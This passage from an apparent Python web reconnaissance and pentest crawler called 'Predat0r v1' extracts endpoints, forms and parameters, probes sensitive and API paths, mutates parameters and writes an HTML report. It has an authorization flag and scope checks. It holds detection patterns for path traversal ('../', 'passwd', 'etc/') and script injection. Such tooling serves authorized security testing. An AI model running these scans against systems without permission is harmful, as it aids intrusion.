            results.append({"page": page_url, "comment": text})
    return results

_JS_PATTERNS = [
    re.compile(r'fetch\s*\(\s*["\`]([^"\`\)]{3,200})["\`]',            re.I),
    re.compile(r'axios\.\w+\s*\(\s*["\`]([^"\`\)]{3,200})["\`]',       re.I),
    re.compile(r'\.open\s*\([^"\']*["\']([^"\']{3,200})["\']',         re.I),
    re.compile(r'new\s+URL\s*\(\s*["\`]([^"\`\)]{3,200})["\`]',        re.I),
    re.compile(r'["\`](/(?:api|v\d+|rest|graphql|admin|auth)[^\s"\`<>]{0,150})["\`]'),
    re.compile(r'["\`](https?://[^\s"\`<>]{5,200})["\`]'),
]

def _extract_js_from_text(text, page_url, source):
    endpoints, seen = [], set()
    skip_prefixes = ("data:","mailto:","tel:","blob:","about:","javascript:")
    for pat in _JS_PATTERNS:
        for m in pat.findall(text):
            ep = m.strip()
            if (ep and ep not in seen and len(ep) < 300
                    and not any(ep.lower().startswith(s) for s in skip_prefixes)
                    and not re.match(r'^[A-Za-z0-9+/]{50,}={0,2}$', ep)):
                seen.add(ep)
                endpoints.append({"page": page_url, "source": source, "endpoint": ep})
    return endpoints

def extract_js_endpoints(soup, page_url, session, logger,
                          collect_external=False, max_js_bytes=512_000):
    endpoints, ext_js = [], []
    for script in soup.find_all("script"):
        src = script.get("src")
        if src:
            full_src    = urljoin(page_url, src)
            is_external = urlparse(full_src).netloc != urlparse(page_url).netloc
            if is_external:
                ext_js.append(full_src)
                if not collect_external:
                    continue
            try:
                r = session.get(full_src, timeout=10)
                if r.status_code == 200 and len(r.content) <= max_js_bytes:
                    endpoints.extend(_extract_js_from_text(r.text, page_url, full_src))
            except Exception as e:
                logger.debug(f"JS fetch {full_src}: {e}")
        elif script.string:
            endpoints.extend(_extract_js_from_text(script.string, page_url, "inline"))
    return endpoints, ext_js

def extract_params(url):
    params, seen = [], set()
    for key, val in parse_qsl(urlsplit(url).query):
        k = key.lower()
        if k in INTERESTING_PARAMS and k not in seen:
            seen.add(k)
            risk_type   = RISKY_PARAMS.get(k,"info")
            risky_value = any(x in val.lower() for x in
                              ["http://","https://","//","../","passwd","etc/","<script"])
            params.append({
                "url": url, "param": key, "value": val,
                "risk_type": risk_type, "risky_value": risky_value
            })
    return params

def extract_server_headers(response, page_url):
    interesting = ["Server","X-Powered-By","X-AspNet-Version","X-Generator",
                   "Via","X-Backend-Server","X-Debug-Token","X-Runtime"]
    found = {h: response.headers[h] for h in interesting if h in response.headers}
    return {"page": page_url, "headers": found} if found else None

def extract_redirect_chain(response):
    chain = []
    for r in response.history:
        chain.append({
            "from":   r.url,
            "to":     r.headers.get("Location",""),
            "status": r.status_code,
            "method": r.request.method if r.request else "?"
        })
    return chain

def extract_page_meta(soup, response, url):
    title       = "N/A"
    description = ""
    if soup.title and soup.title.string:
        title = soup.title.string.strip()
    meta_desc = soup.find("meta", attrs={"name": re.compile(r"description",re.I)})
    if meta_desc:
        description = meta_desc.get("content","")[:200]
    return {
        "page":           url,
        "title":          title,
        "description":    description,
        "content_length": len(response.content),
        "status":         response.status_code,
        "content_type":   response.headers.get("Content-Type","")
    }

def detect_dom_xss(soup, page_url):
    findings = []
    seen     = set()
    for script in soup.find_all("script"):
        text = script.string or ""
        for sink in DOM_XSS_SINKS:
            if sink in text and sink not in seen:
                context = ""
                idx = text.find(sink)
                if idx >= 0:
                    context = text[max(0,idx-80):idx+80].replace("\n"," ").strip()
                seen.add(sink)
                findings.append({
                    "type":    "dom_xss_sink",
                    "sev":     "medium",
                    "page":    page_url,
                    "sink":    sink,
                    "context": context[:150]
                })
    return findings

# ══════════════════════════════════════════
#  VULNERABILITY HINTS
# ══════════════════════════════════════════
def detect_vulns(forms, params, missing_headers,
                 cookie_issues, page_url, technologies):
    findings = []
    for form in forms:
        if form["method"] == "GET" and form["has_password_field"]:
            findings.append({
                "sev":  "high",
                "type": "form",
                "cvss": "7.5",
                "msg":  f"Password in GET form → {page_url}"
            })
        if not form["has_csrf_token"] and form["method"] == "POST":
            findings.append({
                "sev":  "medium",
                "type": "csrf",
                "cvss": SEVERITY_SCORE["csrf"]["cvss"],
                "msg":  f"POST form missing CSRF → {form['action']}"
            })
        if form["has_file_upload"]:
            findings.append({
                "sev":  "medium",
                "type": "upload",
                "cvss": SEVERITY_SCORE["upload"]["cvss"],
                "msg":  f"File upload form → {page_url}"
            })
    for p in params:
        risk = p.get("risk_type","info")
        sev  = "high" if risk in ("rce","lfi") and p["risky_value"] else \
               "medium" if risk in ("rce","lfi","open_redirect","sqli") else "low"
        cvss = SEVERITY_SCORE.get(risk, {}).get("cvss", "N/A")
        if risk != "info":
            findings.append({
                "sev":  sev,
                "type": risk,
                "cvss": cvss,
                "msg":  f"[{risk.upper()}] CVSS:{cvss} {p['param']}={p['value'][:30]} @ {p['url']}"
            })
    for h in missing_headers:
        sev = "medium" if h in ("Content-Security-Policy","Strict-Transport-Security") else "low"
        findings.append({
            "sev":  sev,
            "type": "header",
            "cvss": SEVERITY_SCORE["header"]["cvss"],
            "msg":  f"Missing [{h}] → {page_url}"
        })
    for ci in cookie_issues:
        findings.append({
            "sev":  "medium",
            "type": "cookie",
            "cvss": SEVERITY_SCORE["cookie"]["cvss"],
            "msg":  ci
        })
    return findings

# ══════════════════════════════════════════
#  ATTACK SURFACE SCORE
# ══════════════════════════════════════════
def calc_surface_score(forms, params, js_eps, vulns,
                        headers_info, auth_required, interesting_urls,
                        mutation_findings, api_findings):
    score  = 0
    score += len(forms)            * 3
    score += len(params)           * 2
    score += len(js_eps)           * 1
    score += len(auth_required)    * 5
    score += len(interesting_urls) * 2
    score += len(headers_info)     * 1
    score += len(api_findings)     * 4
    score += sum(SEV_WEIGHTS.get(v["sev"],0) for v in vulns)
    score += sum(SEV_WEIGHTS.get(v["sev"],0) * 2 for v in mutation_findings)

    if   score >= 100: return score, "CRITICAL", RED
    elif score >= 50:  return score, "HIGH",     YELLOW
    elif score >= 20:  return score, "MEDIUM",   CYAN
    else:              return score, "LOW",      GREEN

# ══════════════════════════════════════════
#  SENSITIVE PATH PROBING
# ══════════════════════════════════════════
def probe_sensitive_paths(session, base_url, scope, logger):
    findings = []
    print(f"\n{YELLOW}[*] Probing sensitive paths...{RESET}")
    for path in SENSITIVE_PATHS:
        url = base_url.rstrip("/") + path
        ok, _ = scope.allowed(url)
        if not ok:
            continue
        try:
            r = session.get(url, timeout=8, allow_redirects=False)
            if r.status_code in (200,301,302,401,403):
                color = RED if r.status_code == 200 else YELLOW
                print(f"  {color}[{r.status_code}]{RESET} {url} ({len(r.content)}b)")
                findings.append({
                    "url": url, "status": r.status_code,
                    "size": len(r.content)
                })
        except Exception:
            pass
    return findings

def discover_apis(session, base_url, scope, logger):
    apis_found = []
    print(f"\n{CYAN}[*] Probing API endpoints...{RESET}")
    for path in API_PATHS:
        url = base_url.rstrip("/") + path
        ok, _ = scope.allowed(url)
        if not ok:
            continue
        try:
            r = session.get(url, timeout=8, allow_redirects=True)
            if r.status_code in (200, 401):
                ct = r.headers.get("Content-Type","")
                is_api = any(t in ct for t in ["json","yaml","graphql","xml"])
                if is_api or r.status_code == 401:
                    color = RED if r.status_code == 200 else YELLOW
                    print(f"  {color}[{r.status_code}]{RESET} {url} ({ct[:40]})")
                    apis_found.append({
                        "url":    url,
                        "status": r.status_code,
                        "type":   ct,
                        "size":   len(r.content)
                    })
                    if r.status_code == 200 and "json" in ct:
                        try:
                            spec = r.json()
                            if "paths" in spec:
                                for ep_path in spec["paths"].keys():
                                    apis_found.append({
                                        "url":    base_url.rstrip("/") + ep_path,
                                        "status": "discovered",
                                        "type":   "openapi_path",
                                        "size":   0
                                    })
                        except Exception:
                            pass
        except Exception as e:
            logger.debug(f"API probe error {url}: {e}")
    return apis_found

# ══════════════════════════════════════════
#  PRIORITY QUEUE
# ══════════════════════════════════════════
def url_priority(url):
    u = url.lower()
    if any(kw in u for kw in ["admin","login","api","graphql","swagger",
                                "actuator","config","backup","oauth","auth"]):
        return 0
    if any(kw in u for kw in ["?","=","upload","panel","debug"]):
        return 1
    return 2

class PriorityQueue:
    def __init__(self):
        self._b    = {0: deque(), 1: deque(), 2: deque()}
        self._lock = Lock()

    def append(self, item):
        url, depth = item
        with self._lock:
            self._b[url_priority(url)].append(item)

    def popleft(self):
        with self._lock:
            for pri in sorted(self._b):
                if self._b[pri]:
                    return self._b[pri].popleft()
        raise IndexError("empty")

    def __bool__(self):
        return any(bool(d) for d in self._b.values())

    def to_list(self):
        result = []
        for d in self._b.values():
            result.extend(list(d))
        return result

# ══════════════════════════════════════════
#  INCREMENTAL OUTPUT
# ══════════════════════════════════════════
def write_jsonl(data, path="results.jsonl"):
    with _results_lock:
        with open(path, "a") as f:
            f.write(json.dumps(data) + "\n")

def save_state(visited, queue_list, state_file="crawl_state.json"):
    state = {
        "visited":        list(visited),
        "queue":          queue_list,
        "content_hashes": list(_content_hashes)[:10000],
        "timestamp":      datetime.now().isoformat()
    }
    with tempfile.NamedTemporaryFile("w", delete=False, suffix=".tmp") as tmp:
        json.dump(state, tmp)
        tmp_path = tmp.name
    shutil.move(tmp_path, state_file)
    print(f"{YELLOW}[*] State saved → {state_file}{RESET}")

def load_state(path="crawl_state.json"):
    with open(path) as f:
        s = json.load(f)
    visited = set(s["visited"])
    queue   = PriorityQueue()
    for u in s.get("queue",[]):
        queue.append(tuple(u) if isinstance(u,list) else (u, 0))
    with _hash_lock:
        _content_hashes.update(s.get("content_hashes",[]))
    print(f"{GREEN}[*] Resumed: {len(visited)} visited{RESET}")
    return visited, queue

# ══════════════════════════════════════════
#  CRAWL ONE PAGE
# ══════════════════════════════════════════
def crawl_page(url, session, args, scope, robots_parser, logger):
    if _shutdown:
        return None
    if args.respect_robots and robots_parser:
        ua = args.user_agent or "*"
        if not robots_parser.can_fetch(ua, url):
            logger.debug(f"[robots] Blocked: {url}")
            return None

    host = urlparse(url).netloc
    sem  = get_host_sem(host, args.concurrency_per_host)
    enforce_host_delay(host, args.delay_min)
    time.sleep(random.uniform(0, args.delay_max - args.delay_min))

    if random.random() < 0.2 and not args.user_agent:
        rotate_ua(session)

    with sem:
        t_start = time.time()
        try:
            response = session.get(url, timeout=args.timeout,
                                   allow_redirects=True, stream=False)
            duration = time.time() - t_start
            status   = response.status_code

            for r in response.history:
                loc = r.headers.get("Location","")
                if loc and not scope.allowed_redirect(url, urljoin(url, loc)):
                    logger.warning(f"{YELLOW}[SCOPE] Redirect off-scope → {loc}{RESET}")
                    return None

            if len(response.history) > args.max_redirects:
                return None

            if status == 429:
                wait = int(response.headers.get("Retry-After",15))
                backoff = wait + random.uniform(3,8)
                logger.warning(f"{YELLOW}[429] Backing off {backoff:.1f}s{RESET}")
                time.sleep(backoff)
                return None

            ct = response.headers.get("Content-Type","")
            if "text/html" not in ct and "application/xhtml" not in ct:
                return None

            if len(response.content) > args.max_bytes:
                return None

            record_response_metrics(status, len(response.content), duration)
            anomalies = detect_anomalies(status, len(response.content), duration, url)

            chash  = hash_content(response.content)
            is_dup = is_duplicate_content(chash)
            soup   = BeautifulSoup(response.text, "html.parser")
            links  = extract_links(soup, url, scope)

            if is_dup:
                return {"url":url,"status":status,"duplicate":True,
                        "links":links,"forms":[],"comments":[],
                        "js_endpoints":[],"external_js":[],
                        "interesting_params":[],"headers":None,
                        "meta":extract_page_meta(soup,response,url),
                        "redirect_chain":[],"technologies":[],
                        "missing_headers":[],"cookie_issues":[],
                        "interesting":False,"vuln_hints":[],"dom_xss":[],
                        "content_hash":chash,"waf":None,"auth_required":False,
                        "anomalies":anomalies}

            forms        = extract_forms(soup, url)
            comments     = extract_comments(soup, url)
            js_eps, extj = extract_js_endpoints(soup, url, session, logger,
                                                 args.external_js, args.max_js_bytes)
            params       = extract_params(url)
            srv_hdrs     = extract_server_headers(response, url)
            redirect_ch  = extract_redirect_chain(response)
            technologies = detect_technologies(response, soup)
            waf          = detect_waf(response)
            missing_h    = check_security_headers(response, url)
            cookie_iss   = check_cookie_security(response, url)
            dom_xss      = detect_dom_xss(soup, url)
            vulns        = detect_vulns(forms, params, missing_h,
                                        cookie_iss, url, technologies)
            meta         = extract_page_meta(soup, response, url)
            interesting  = any(k in url.lower() for k in INTERESTING_KEYWORDS)

            if waf and not args.silent:
                print(f"  {RED}[WAF] {waf}{RESET}")
            if anomalies and not args.silent:
                for an in anomalies:
                    print(f"  {YELLOW}[ANOMALY] {an}{RESET}")

            return {
                "url":                url,
                "status":             status,
                "duplicate":          False,
                "meta":               meta,
                "links":              links,
                "forms":              forms,
                "comments":           comments,
                "js_endpoints":       js_eps,
                "external_js":        extj,
                "interesting_params": params,
                "headers":            srv_hdrs,
                "redirect_chain":     redirect_ch,
                "technologies":       technologies,
                "waf":                waf,
                "missing_headers":    missing_h,
                "cookie_issues":      cookie_iss,
                "dom_xss":            dom_xss,
                "interesting":        interesting,
                "vuln_hints":         vulns,
                "content_hash":       chash,
                "auth_required":      status == 401,
                "anomalies":          anomalies
            }

        except requests.exceptions.SSLError:
            logger.warning(f"{RED}[SSL]{RESET} {url}")
        except requests.exceptions.ConnectionError:
            logger.warning(f"{RED}[CONN]{RESET} {url}")
        except requests.exceptions.Timeout:
            logger.warning(f"{RED}[TIMEOUT]{RESET} {url}")
        except Exception as e:
            logger.debug(f"[ERR] {url}: {e}")
    return None

# ══════════════════════════════════════════
#  HELPERS
# ══════════════════════════════════════════
def _parse_cookies(cookie_str):
    cookies = {}
    if cookie_str:
        for pair in cookie_str.split(";"):
            pair = pair.strip()
            if "=" in pair:
                k, v = pair.split("=",1)
                cookies[k.strip()] = v.strip()
    return cookies

# ══════════════════════════════════════════
#  NEW: HTML REPORT GENERATOR
# ══════════════════════════════════════════
def generate_html_report(output_data, screenshots_dir, report_file="report.html"):
    """Generate a professional HTML pentest report."""

    engagement  = output_data.get("engagement", {})
    meta        = output_data.get("meta", {})
    vulns       = output_data.get("vuln_hints", [])
    mutations   = output_data.get("mutation_findings", [])
    interesting = output_data.get("interesting_urls", [])
    forms       = output_data.get("forms", [])
    comments    = output_data.get("comments", [])
    sensitive   = output_data.get("sensitive_findings", [])
    cms_finds   = output_data.get("cms_findings", [])
    apis        = output_data.get("api_findings", [])
    score       = meta.get("attack_surface", {}).get("score", 0)
    label       = meta.get("attack_surface", {}).get("label", "N/A")
    technologies = meta.get("technologies", [])
    wafs         = meta.get("wafs_detected", [])

    score_color = "#ff4444" if label == "CRITICAL" else \
                  "#ff8800" if label == "HIGH" else \
                  "#ffcc00" if label == "MEDIUM" else "#44ff44"

    # Build vulnerability rows
    vuln_rows = ""
    all_vulns = sorted(vulns + mutations,
                       key=lambda x: SEV_WEIGHTS.get(x.get("sev","info"), 0),
                       reverse=True)
    for v in all_vulns[:50]:
        sev = v.get("sev","info").upper()
        cvss = v.get("cvss", "N/A")
        vtype = v.get("type","").upper()
        msg = v.get("msg", v.get("url",""))
        row_color = "#ff4444" if sev in ("CRITICAL","HIGH") else \
                    "#ff8800" if sev == "MEDIUM" else \
                    "#4488ff" if sev == "LOW" else "#888888"
        vuln_rows += f"""
        <tr>
            <td><span style="color:{row_color};font-weight:bold">{sev}</span></td>
            <td>{cvss}</td>
            <td>{vtype}</td>
            <td style="font-size:0.85em">{msg[:120]}</td>
        </tr>"""

    # Build screenshots section
    screenshots_html = ""
    if os.path.exists(screenshots_dir):
        shots = os.listdir(screenshots_dir)
        if shots:
            screenshots_html = "<h2>📸 Screenshots</h2><div class='screenshots'>"
            for shot in shots[:20]:
                path = os.path.join(screenshots_dir, shot)
                screenshots_html += f"""
                <div class='screenshot'>
                    <img src='{path}' alt='{shot}' loading='lazy'/>
                    <p>{shot.replace('_','/')[:60]}</p>
                </div>"""
            screenshots_html += "</div>"

    # Build interesting URLs
    interesting_html = ""
    for u in interesting[:30]:
        interesting_html += f"<li><a href='{u}' target='_blank'>{u}</a></li>"

    # Build sensitive paths
    sensitive_html = ""
    for s in sensitive:
        color = "red" if s["status"] == 200 else "orange"
        sensitive_html += f"""
        <tr>
            <td style='color:{color}'>[{s['status']}]</td>
            <td><a href='{s['url']}' target='_blank'>{s['url']}</a></td>
            <td>{s['size']}b</td>
        </tr>"""

    # Build CMS findings
    cms_html = ""
    for c in cms_finds:
        color = "red" if c["status"] == 200 else "orange"
        cms_html += f"""
        <tr>
            <td>{c['cms']}</td>
            <td style='color:{color}'>[{c['status']}]</td>
            <td><a href='{c['url']}' target='_blank'>{c['path']}</a></td>
            <td>{c['sev'].upper()}</td>
        </tr>"""

    html = f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Predat0r v1 — Pentest Report</title>
<style>
  :root {{
    --bg: #0d1117;
    --surface: #161b22;
    --border: #30363d;
    --text: #c9d1d9;
    --accent: #58a6ff;
    --red: #ff4444;
    --green: #3fb950;
    --yellow: #d29922;
  }}
  * {{ box-sizing: border-box; margin: 0; padding: 0; }}
  body {{ background: var(--bg); color: var(--text);
          font-family: 'Courier New', monospace; padding: 2rem; }}
  h1 {{ color: var(--accent); font-size: 2rem; margin-bottom: 0.5rem; }}
  h2 {{ color: var(--accent); font-size: 1.2rem;
        margin: 2rem 0 1rem; border-bottom: 1px solid var(--border);
        padding-bottom: 0.5rem; }}
  .header {{ background: var(--surface); border: 1px solid var(--border);
             border-radius: 8px; padding: 1.5rem; margin-bottom: 2rem; }}
  .meta-grid {{ display: grid; grid-template-columns: repeat(auto-fit, minmax(200px,1fr));
                gap: 1rem; margin: 1rem 0; }}
  .meta-card {{ background: var(--bg); border: 1px solid var(--border);
                border-radius: 6px; padding: 1rem; }}
  .meta-card .label {{ color: #8b949e; font-size: 0.8rem; margin-bottom: 0.3rem; }}
  .meta-card .value {{ color: var(--text); font-size: 1.1rem; font-weight: bold; }}
  .score {{ font-size: 2rem; font-weight: bold; color: {score_color}; }}
  table {{ width: 100%; border-collapse: collapse; margin: 1rem 0; }}
  th {{ background: var(--surface); color: var(--accent);
        padding: 0.75rem; text-align: left; border-bottom: 2px solid var(--border); }}
  td {{ padding: 0.6rem 0.75rem; border-bottom: 1px solid var(--border);
        font-size: 0.9em; }}
  tr:hover {{ background: var(--surface); }}
  a {{ color: var(--accent); text-decoration: none; }}
  a:hover {{ text-decoration: underline; }}
  ul {{ padding-left: 1.5rem; }}
  li {{ margin: 0.4rem 0; font-size: 0.9em; }}
  .badge {{ display: inline-block; padding: 2px 8px; border-radius: 4px;
            font-size: 0.8em; font-weight: bold; }}
  .badge-red {{ background: #ff444420; color: #ff4444; border: 1px solid #ff4444; }}
  .badge-yellow {{ background: #d2992220; color: #d29922; border: 1px solid #d29922; }}
  .badge-blue {{ background: #58a6ff20; color: #58a6ff; border: 1px solid #58a6ff; }}
  .screenshots {{ display: grid; grid-template-columns: repeat(auto-fill, minmax(300px,1fr));
                  gap: 1rem; margin: 1rem 0; }}
  .screenshot {{ background: var(--surface); border: 1px solid var(--border);
                 border-radius: 6px; padding: 0.5rem; }}
  .screenshot img {{ width: 100%; border-radius: 4px; }}
  .screenshot p {{ font-size: 0.7em; color: #8b949e; margin-top: 0.3rem;
                   word-break: break-all; }}
  .footer {{ margin-top: 3rem; text-align: center; color: #8b949e; font-size: 0.8em; }}
  .warning {{ background: #ff444410; border: 1px solid #ff4444;
              border-radius: 6px; padding: 1rem; margin: 1rem 0;
              color: #ff4444; font-size: 0.9em; }}
</style>
</head>
<body>

<div class="header">
  <h1>🕷 Predat0r v1 — Pentest Report</h1>
  <p style="color:#8b949e;margin-top:0.5rem">
    Generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')} |
    Duration: {get_duration()}
  </p>

  <div class="meta-grid">
    <div class="meta-card">
      <div class="label">TARGET</div>
      <div class="value">{meta.get('target','N/A')}</div>
    </div>
    <div class="meta-card">
      <div class="label">ENGAGEMENT ID</div>
      <div class="value">{engagement.get('engagement_id','N/A')}</div>
    </div>
    <div class="meta-card">
      <div class="label">CLIENT</div>
      <div class="value">{engagement.get('client','N/A')}</div>
    </div>
    <div class="meta-card">
      <div class="label">AUTHORIZED BY</div>
      <div class="value">{engagement.get('authorized_by','N/A')}</div>
    </div>
    <div class="meta-card">
      <div class="label">PAGES CRAWLED</div>
      <div class="value">{meta.get('pages_crawled',0)}</div>
    </div>
    <div class="meta-card">
      <div class="label">ATTACK SURFACE</div>
      <div class="value score">{score} — {label}</div>
    </div>
  </div>

  <div style="margin-top:1rem">
    <strong>Technologies:</strong>
    {' '.join(f'<span class="badge badge-blue">{t}</span>' for t in technologies) or 'None detected'}
  </div>
  <div style="margin-top:0.5rem">
    <strong>WAF Detected:</strong>
    {' '.join(f'<span class="badge badge-red">{w}</span>' for w in wafs) or
    '<span class="badge badge-blue">None</span>'}
  </div>
</div>

<div class="warning">
  ⚠️ This report is confidential. Only share with authorized personnel.
  Unauthorized distribution may violate your engagement agreement.
</div>

<h2>🚨 Vulnerability Findings</h2>
<table>
  <tr>
    <th>Severity</th><th>CVSS</th><th>Type</th><th>Description</th>
  </tr>
  {vuln_rows if vuln_rows else '<tr><td colspan="4">No vulnerabilities found</td></tr>'}
</table>

<h2>🔍 Sensitive Paths</h2>
<table>
  <tr><th>Status</th><th>URL</th><th>Size</th></tr>
  {sensitive_html if sensitive_html else '<tr><td colspan="3">No sensitive paths found</td></tr>'}
</table>

<h2>🧩 CMS-Specific Findings</h2>
<table>
  <tr><th>CMS</th><th>Status</th><th>Path</th><th>Severity</th></tr>
  {cms_html if cms_html else '<tr><td colspan="4">No CMS findings</td></tr>'}
</table>

<h2>⭐ Interesting URLs</h2>
<ul>
  {interesting_html if interesting_html else '<li>No interesting URLs found</li>'}
</ul>

{screenshots_html}

<h2>📋 Forms Found</h2>
<table>
  <tr><th>Page</th><th>Method</th><th>Action</th><th>CSRF</th><th>Upload</th></tr>
  {''.join(f"<tr><td>{f['page'][:50]}</td><td>{f['method']}</td><td>{f['action'][:50]}</td><td>{'✅' if f['has_csrf_token'] else '❌'}</td><td>{'⚠️' if f['has_file_upload'] else '-'}</td></tr>" for f in forms[:20])
    or '<tr><td colspan="5">No forms found</td></tr>'}
</table>

<h2>💬 Developer Comments</h2>
<ul>
  {''.join(f"<li><code>{c['comment'][:150]}</code> — <small>{c['page'][:60]}</small></li>" for c in comments[:20])
    or '<li>No comments found</li>'}
</ul>

<div class="footer">
  <p>Predat0r v1 | Coded by Morgan | For authorized use only</p>
  <p>Report generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}</p>
</div>

</body>
</html>"""

    with open(report_file, "w") as f:
        f.write(html)

    print(f"{GREEN}[*] HTML report → {BOLD}{report_file}{RESET}")
    return report_file

# ══════════════════════════════════════════
#  MAIN CRAWL
# ══════════════════════════════════════════
def crawl(args):
    global ENGAGEMENT_START
    ENGAGEMENT_START = datetime.now()

    logger = setup_logger(args.verbose, args.silent)

    # ── Authorization gate — ALL modes require it ──
    if not args.authorized:
        print(f"{RED}[!] You must confirm authorization with --authorized{RESET}")
        print(f"{RED}[!] Only test systems you have EXPLICIT written permission to test{RESET}")
        sys.exit(2)

    engagement = {
        "engagement_id": args.engagement_id,
        "client":        args.client,
        "authorized_by": args.authorized_by,
        "purpose":       args.purpose,
        "started":       ENGAGEMENT_START.isoformat()
    }

    # ── Log engagement start ──
    log_engagement(f"Engagement started | Target: {args.url} | "
                   f"ID: {args.engagement_id or 'N/A'} | "
                   f"Client: {args.client or 'N/A'} | "
                   f"Authorized by: {args.authorized_by or 'N/A'}")

    # Notify engagement start
    notify(args.webhook,
           f"Scan started: {args.url} | ID:{args.engagement_id or 'N/A'}",
           "info")

    cookies = _parse_cookies(args.cookies)

    allowed_ports = list(map(int, args.allowed_ports.split(","))) \
        if args.allowed_ports else [80,443,8080,8443]

    scope = Scope(
        allowed_domain   = urlparse(args.url).netloc,
        allow_subdomains = args.subdomains,
        allow_private    = args.allow_private,
        allowed_ports    = allowed_ports
    )

    session   = make_session(args, cookies)
    start_url = canonical_url(args.url, args.allow_private)
    if not start_url:
        print(f"{RED}[!] Invalid or unsafe URL.{RESET}")
        sys.exit(1)

    # ── Create output directory ──
    output_dir = args.output_dir
    os.makedirs(output_dir, exist_ok=True)
    screenshots_dir = os.path.join(output_dir, "screenshots")

    if args.resume and os.path.exists(args.state_file):
        visited, queue = load_state(args.state_file)
    else:
        visited = set()
        queue   = PriorityQueue()
        queue.append((start_url, 0))

    robots_parser        = get_robots(session, start_url,
                                       args.user_agent or "*", logger)
    disallowed, sitemaps = robots_raw_info(session, start_url, logger)
    sitemap_urls         = fetch_sitemap(session, sitemaps, start_url,
                                         logger, args.allow_private)
    for su in sitemap_urls:
        if su not in visited:
            queue.append((su, 0))

    # Aggregated data
    all_urls, all_meta           = [], []
    all_forms, all_comments      = [], []
    all_js_eps, all_ext_js       = [], []
    all_params, all_headers      = [], []
    all_vulns, all_redirects     = [], []
    all_dom_xss                  = []
    all_technologies, all_wafs   = set(), set()
    interesting_urls             = []
    auth_required                = []
    all_anomalies                = []
    mutation_findings            = []
    form_sigs                    = set()

    print(f"\n{BOLD}{BLUE}[*] Started        : {WHITE}{engagement['started']}{RESET}")
    print(f"{BOLD}{BLUE}[*] Target         : {WHITE}{start_url}{RESET}")
    print(f"{BOLD}{BLUE}[*] Mode           : {WHITE}{'RECON ONLY' if args.recon_only else 'FULL ACTIVE'}{RESET}")
    print(f"{BOLD}{BLUE}[*] Threads        : {WHITE}{args.threads}{RESET}")
    print(f"{BOLD}{BLUE}[*] Screenshots    : {WHITE}{args.screenshots}{RESET}")
    print(f"{BOLD}{BLUE}[*] Webhook        : {WHITE}{'Set' if args.webhook else 'Not set'}{RESET}\n")

    # ── Main crawl loop ──
    with ThreadPoolExecutor(max_workers=args.threads) as executor:
        futures = {}

        while (queue or futures) and len(visited) < args.max_pages and not _shutdown:

            while queue and len(futures) < args.threads * 2 and not _shutdown:
                try:
                    url, depth = queue.popleft()
                except IndexError:
                    break
                if depth > args.max_depth:
                    continue
                ok, reason = scope.allowed(url)
                if not ok:
                    logger.debug(f"[SCOPE] {url}: {reason}")
                    continue
                with _visited_lock:
                    if url in visited:
                        continue
                    visited.add(url)
                future = executor.submit(
                    crawl_page, url, session, args, scope, robots_parser, logger
                )
                futures[future] = (url, depth)

            done = [f for f in list(futures.keys()) if f.done()]
            if not done:
                time.sleep(0.10)
                continue

            for future in done:
                url, depth = futures.pop(future)
                data = future.result()
                if not data:
                    continue

                all_urls.append(data["url"])
                all_meta.append(data["meta"])

                if not args.silent:
                    sc  = GREEN if data["status"] == 200 else YELLOW
                    dup = f" {DIM}[dup]{RESET}" if data.get("duplicate") else ""
                    print(f"{sc}[{data['status']}]{RESET}{dup} "
                          f"{data['url']} "
                          f"{CYAN}| {data['meta']['title'][:35]}{RESET}")

                if data.get("duplicate"):
                    for link in data["links"]:
                        if link not in visited:
                            queue.append((link, depth+1))
                    continue

                if data["auth_required"]:
                    auth_required.append(data["url"])

                if data["interesting"]:
                    interesting_urls.append(data["url"])
                    # Take screenshot of interesting pages
                    if args.screenshots:
                        shot = take_screenshot(data["url"], output_dir, logger)
                        if shot:
                            print(f"  {CYAN}[📸] Screenshot: {shot}{RESET}")

                if data["waf"]:
                    all_wafs.add(data["waf"])
                    log_engagement(f"WAF detected: {data['waf']} on {url}")
                    notify(args.webhook,
                           f"WAF detected: {data['waf']} | {url}", "medium")

                if data["technologies"]:
                    all_technologies.update(data["technologies"])

                if data["redirect_chain"]: all_redirects.extend(data["redirect_chain"])
                if data["anomalies"]:      all_anomalies.extend(data["anomalies"])
                if data["dom_xss"]:        all_dom_xss.extend(data["dom_xss"])

                for form in data["forms"]:
                    sig = (form["action"], form["method"],
                           tuple(i["name"] for i in form["inputs"]))
                    if sig not in form_sigs:
                        form_sigs.add(sig)
                        all_forms.append(form)

                all_comments.extend(data["comments"])
                all_js_eps.extend(data["js_endpoints"])
                all_ext_js.extend(data["external_js"])
                all_params.extend(data["interesting_params"])
                all_vulns.extend(data["vuln_hints"])
                if data["headers"]:
                    all_headers.append(data["headers"])

                # ── ACTIVE phase: only if NOT recon-only ──
                if not args.recon_only:
                    if args.mutate and data["interesting_params"]:
                        mf = mutate_params(session, data["url"],
                                           data["interesting_params"],
                                           args, logger, scope)
                        mutation_findings.extend(mf)
                        for m in mf:
                            if m["sev"] in ("critical","high"):
                                log_engagement(
                                    f"[{m['sev'].upper()}] Mutation finding: "
                                    f"{m['type']} param={m['param']} @ {m['url']}"
                                )
                                notify(args.webhook,
                                       f"[{m['sev'].upper()}] {m['type']} "
                                       f"CVSS:{m.get('cvss','?')} @ {m['url']}",
                                       m["sev"])

                write_jsonl({
                    "url":    data["url"],
                    "status": data["status"],
                    "title":  data["meta"]["title"],
                    "tech":   data["technologies"],
                    "waf":    data["waf"],
                    "forms":  len(data["forms"]),
                    "params": len(data["interesting_params"]),
                    "vulns":  [v["sev"] for v in data["vuln_hints"]],
                    "depth":  depth,
                    "ts":     datetime.now().isoformat()
                })

                for link in data["links"]:
                    if link not in visited:
                        queue.append((link, depth+1))

    # ── Active phase extras ──
    api_findings       = []
    sensitive_findings = []
    cms_findings       = []

    if not args.recon_only and args.probe_sensitive:
        api_findings       = discover_apis(session, start_url, scope, logger)
        sensitive_findings = probe_sensitive_paths(session, start_url, scope, logger)

    # ── CMS-specific checks ──
    if all_technologies:
        cms_findings = probe_cms_paths(
            session, start_url, list(all_technologies),
            scope, logger, args.webhook
        )

    if _shutdown:
        save_state(visited, queue.to_list(), args.state_file)

    # ══════════════════════════════════════
    #  SUMMARY
    # ══════════════════════════════════════
    score, label, score_color = calc_surface_score(
        all_forms, all_params, all_js_eps, all_vulns,
        all_headers, auth_required, interesting_urls,
        mutation_findings, api_findings
    )

    duration = get_duration()

